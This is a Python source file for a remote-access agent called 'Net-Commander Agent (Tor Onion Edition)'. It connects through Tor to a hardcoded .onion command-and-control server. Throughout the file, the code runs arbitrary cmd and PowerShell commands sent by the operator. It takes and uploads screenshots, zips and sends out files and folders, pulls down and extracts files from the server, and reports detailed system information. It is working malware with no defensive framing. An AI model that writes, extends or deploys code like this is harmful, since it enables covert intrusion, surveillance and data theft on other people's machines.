# main.py - Net-Commander Agent (Tor Onion Edition - FINAL WORKING VERSION)
import socks
import socket
import os
import sys
import time
import json
import shutil
import platform
import subprocess
import zipfile

# ================= TOR PROXY SETUP =================
PROXY_IP = "127.0.0.1"

def find_tor_port():
    for port in [9050, 9150, 9051]:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            if s.connect_ex((PROXY_IP, port)) == 0:
                s.close()
                return port
            s.close()
        except:
            pass
    return 9050

PROXY_PORT = find_tor_port()

try:
    socks.set_default_proxy(socks.SOCKS5, PROXY_IP, PROXY_PORT)
    socket.socket = socks.socksocket
except Exception as e:
    print(f"[!] Proxy Error: {e}")

# ================= IMPORTS & CONFIG =================
import socketio
import requests
from urllib3.util.retry import Retry
from requests.adapters import HTTPAdapter

try:
    from PIL import ImageGrab
    HAS_SCREENSHOT = True
except ImportError:
    HAS_SCREENSHOT = False

try:
    import psutil
    HAS_PSUTIL = True
except ImportError:
    HAS_PSUTIL = False

try:
    import speedtest
    HAS_SPEEDTEST = True
except ImportError:
    HAS_SPEEDTEST = False

SERVER_ONION = "ahyxlgx7m7ggyhyeiz6ghv3qqyxt3pk5x56iaj3dajsbozwdfxwbmzqd.onion"
SERVER_URL = f"http://{SERVER_ONION}"
NAME = socket.gethostname()
current_directory = os.getcwd()

TOR_PROXIES = {
    'http':  f'socks5h://127.0.0.1:9051',
    'https': 'socks5h://127.0.0.1:9051'
}

# ================= HTTP SESSION =================
session = requests.Session()
session.proxies.update(TOR_PROXIES)
session.headers.update({
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Gecko/20100101 Firefox/129.0"
})

retry_strategy = Retry(total=10, backoff_factor=1, status_forcelist=[429, 500, 502, 503, 504])
adapter = HTTPAdapter(max_retries=retry_strategy)
session.mount("http://", adapter)
session.mount("https://", adapter)

# ================= SOCKETIO CLIENT =================
sio = socketio.Client(
    reconnection=True,
    reconnection_attempts=0,
    reconnection_delay=5,
    reconnection_delay_max=20, 
    request_timeout=120,
    http_session=session,
    logger=False,
    engineio_logger=False
)

CACHED_SPEED = {"down": 0.0, "up": 0.0, "ping": 0}
LAST_COMMAND = ""  # Stores the exact command received from commander

# ================= UTILITY FUNCTIONS =================
def get_size(bytes_val, suffix="B"):
    factor = 1024
    for unit in ["", "K", "M", "G", "T", "P"]:
        if bytes_val < factor:
            return f"{bytes_val:.2f}{unit}{suffix}"
        bytes_val /= factor
    return f"{bytes_val:.2f}E{suffix}"

def upload_to_server(path_arg, delete_after=False):
    full_path = os.path.join(current_directory, path_arg)
    if not os.path.exists(full_path):
        return f"[Error] Path not found: {path_arg}"

    final_file = full_path
    is_temp_zip = False

    if os.path.isdir(full_path):
        try:
            print(f"[*] Compressing folder: {path_arg}...")
            shutil.make_archive(full_path, 'zip', full_path)
            final_file = full_path + ".zip"
            is_temp_zip = True
        except Exception as e:
            return f"[Error] Compression failed: {e}"

    filename = os.path.basename(final_file)
    try:
        print(f"[*] Uploading: {filename}")
        with open(final_file, "rb") as f:
            files = {'file': (filename, f)}
            requests.post(f"{SERVER_URL}/upload", files=files, proxies=TOR_PROXIES, timeout=600)
        msg = f"[+] Uploaded: {filename}"
        if is_temp_zip:
            os.remove(final_file)
            msg += " (folder zipped)"
        elif delete_after:
            os.remove(final_file)
            msg += " (file deleted after upload)"
        return msg
    except Exception as e:
        return f"[Error] Upload failed: {e}"

def download_from_server(filename):
    save_path = os.path.join(current_directory, filename)
    print(f"[*] Downloading: {filename}")
    try:
        with requests.get(f"{SERVER_URL}/download/{filename}", proxies=TOR_PROXIES, stream=True, timeout=600) as r:
            if r.status_code != 200:
                return f"[Error] HTTP {r.status_code}"
            total = int(r.headers.get('content-length', 0))
            with open(save_path, 'wb') as f:
                dl = 0
                for chunk in r.iter_content(chunk_size=4096):
                    if chunk:
                        f.write(chunk)
                        dl += len(chunk)
                        if total > 0:
                            done = int(50 * dl / total)
                            sys.stdout.write(f"\r[*] [{'█' * done}{' ' * (50-done)}] { (dl/total*100):.1f}%")
                            sys.stdout.flush()
            print("\n[+] Download completed")
            msg = f"[+] Saved: {filename}"

            if filename.endswith(".zip"):
                try:
                    folder = filename[:-4]
                    extract_path = os.path.join(current_directory, folder)
                    print(f"[*] Extracting to folder: {folder}")
                    with zipfile.ZipFile(save_path, 'r') as z:
                        z.extractall(extract_path)
                    os.remove(save_path)
                    msg += f" → Extracted to /{folder}"
                except Exception as e:
                    msg += f" (unzip error: {e})"
            return msg
    except Exception as e:
        return f"[Error] Download failed: {e}"

def take_screenshot():
    if not HAS_SCREENSHOT:
        return "[Error] Pillow not installed (pip install pillow)"
    try:
        fname = f"screen_{NAME}_{int(time.time())}.png"
        ImageGrab.grab().save(fname)
        return upload_to_server(fname, delete_after=True)
    except Exception as e:
        return f"[Error] Screenshot failed: {e}"

def get_public_ip_info():
    try:
        r = requests.get("http://icanhazip.com", timeout=15, proxies=TOR_PROXIES)
        if r.status_code == 200:
            ip = r.text.strip()
            return {"query": ip, "country": "Tor Exit", "isp": "Tor Network"}
    except:
        pass
    return {"query": "Hidden", "country": "Tor", "isp": "Tor"}

def get_internet_speed():
    global CACHED_SPEED
    if not HAS_SPEEDTEST:
        return "[Error] speedtest-cli not installed"

    print("[*] Running REAL speedtest (bypassing Tor)...")

    try:
        real_socket = socket.socket
        socks.set_default_proxy() 
        socket.socket = real_socket

        st = speedtest.Speedtest(secure=True)
        st.get_best_server()
        down = st.download() / 1_000_000
        up = st.upload() / 1_000_000
        ping = st.results.ping

        # إرجاع الـ proxy تاني
        socks.set_default_proxy(socks.SOCKS5, PROXY_IP, PROXY_PORT)
        socket.socket = socks.socksocket

        CACHED_SPEED = {"down": round(down, 2), "up": round(up, 2), "ping": int(ping)}
        return f"[REAL Speedtest]\nPing: {ping}ms | ↓ {down:.2f} Mbps | ↑ {up:.2f} Mbps"

    except Exception as e:
        # لو فشل، نرجع الـ proxy ونرجع خطأ
        socks.set_default_proxy(socks.SOCKS5, PROXY_IP, PROXY_PORT)
        socket.socket = socks.socksocket
        CACHED_SPEED = {"down": 0.0, "up": 0.0, "ping": 0}
        return f"[Error] Real speedtest failed: {e}"

def get_json_stats():
    if not HAS_PSUTIL:
        return json.dumps({"error": "psutil missing"})

    if "overview" in LAST_COMMAND or "#stats_json" in LAST_COMMAND:
        if HAS_SPEEDTEST:
            print("[*] Running REAL speedtest for overview...")
            get_internet_speed() 

    ram = psutil.virtual_memory()

    disks = []
    for part in psutil.disk_partitions(all=False):
        try:
            usage = psutil.disk_usage(part.mountpoint)
            disks.append({
                "device": part.device,
                "total": usage.total,
                "used": usage.used,
                "free": usage.free
            })
        except:
            continue

    freq = psutil.cpu_freq()

    return json.dumps({
        "type": "json_stats",
        "cpu_count": psutil.cpu_count(),
        "cpu_load": psutil.cpu_percent(interval=1),
        "cpu_freq": round(freq.current, 0) if freq else 0,
        "ram_total": ram.total,
        "ram_used": ram.used,
        "ram_free": ram.available,
        "net_down": CACHED_SPEED["down"],
        "net_up": CACHED_SPEED["up"],
        "net_ping": CACHED_SPEED["ping"],
        "disks": disks                   
    }, separators=(',', ':'))

def get_detailed_system_report():
    if not HAS_PSUTIL:
        return "[Error] psutil required"

    is_full = "info full" in LAST_COMMAND

    if is_full and HAS_SPEEDTEST:
        print("[*] Running speedtest for full info...")
        get_internet_speed()

    report = [f"\n{'='*22} SYSTEM INTEL - {NAME} {'='*22}"]
    uname = platform.uname()
    report.append(f"OS      : {uname.system} {uname.release} ({uname.version})")
    report.append(f"Arch    : {uname.machine}")
    report.append(f"Node    : {uname.node}")
    report.append(f"CPU     : {psutil.cpu_count(logical=False)} phys / {psutil.cpu_count()} log")

    ram = psutil.virtual_memory()
    report.append(f"RAM     : {get_size(ram.total)} total, {ram.percent}% used")

    report.append("Disk    :")
    for part in psutil.disk_partitions(all=False):
        try:
            usage = shutil.disk_usage(part.mountpoint)
            report.append(f"  {part.device} → {get_size(usage.total)} (Free: {get_size(usage.free)})")
        except:
            pass

    local_ip = socket.gethostbyname(socket.gethostname())
    report.append(f"Local IP: {local_ip}")

    pub = get_public_ip_info()
    report.append(f"Public  : {pub['query']} ({pub['country']}) [{pub['isp']}]")

    if is_full and CACHED_SPEED["down"] > 0:
        report.append(f"Internet: ↓ {CACHED_SPEED['down']} Mbps | ↑ {CACHED_SPEED['up']} Mbps | Ping: {CACHED_SPEED['ping']}ms")

    report.append("="*68)
    return "\n".join(report)

# ================= SOCKETIO EVENTS =================
@sio.event
def connect():
    global current_directory
    current_directory = os.getcwd()
    sio.emit("register", {"name": NAME, "platform": platform.platform()})
    print(f"[+] Connected to C2 Server | Client: {NAME}")

@sio.event
def disconnect():
    print("[-] Disconnected from server")

@sio.on("exec_cmd")
def exec_cmd(data):
    global current_directory, LAST_COMMAND
    raw_cmd = data.get("cmd", "").strip()
    LAST_COMMAND = raw_cmd.lower()          # Save lowercase for detection
    cmd = raw_cmd.strip("\"'")               # Clean command
    shell_type = data.get("shell", "cmd")
    output = ""

    print(f"[*] Command received: {cmd}")

    # === Priority order is critical ===
    if cmd == "#screenshot":
        output = take_screenshot()

    elif cmd == "#stats_json":                     # overview uses this
        output = get_json_stats()

    elif cmd == "#speedtest":
        output = get_internet_speed()

    elif cmd.startswith("#upload "):
        output = upload_to_server(cmd[8:].strip())

    elif cmd.startswith("#download "):
        output = download_from_server(cmd[10:].strip())

    elif cmd.lower() == "info" or cmd.lower() == "info full":
        output = get_detailed_system_report()

    elif cmd.lower().startswith("cd "):
        try:
            target = os.path.expanduser(cmd[3:].strip() or "~")
            new_dir = os.path.abspath(target)
            if os.path.isdir(new_dir):
                current_directory = new_dir
                os.chdir(new_dir)
                output = f"[+] Directory changed to: {current_directory}"
            else:
                output = "[Error] Directory not found"
        except Exception as e:
            output = f"[Error] {e}"

    else:
        # Normal shell command
        try:
            shell_cmd = ["powershell", "-Command", cmd] if shell_type == "powershell" else ["cmd", "/c", cmd]
            result = subprocess.run(shell_cmd, cwd=current_directory, capture_output=True, text=True, timeout=300)
            output = result.stdout + result.stderr
            if not output.strip():
                output = "[Done] No output"
        except Exception as e:
            output = f"[Error] Command failed: {e}"

    sio.emit("cmd_result", {"client": NAME, "output": output, "cwd": current_directory})

# ================= MAIN LOOP =================
def main():
    print("[*] Starting Net-Commander Agent (Tor Edition)")
    print(f"[*] C2 Server: {SERVER_URL}")
    print(f"[*] Tor Proxy: {PROXY_IP}:{PROXY_PORT}")
    print("[*] Waiting for connection...")

    while True:
        try:
            if not sio.connected:
                sio.connect(SERVER_URL, transports=["polling", "websocket"], wait_timeout=120)
                sio.wait()
        except Exception as e:
            print(f"[!] Connection failed: {e}")
            time.sleep(10)

if __name__ == "__main__":
    main()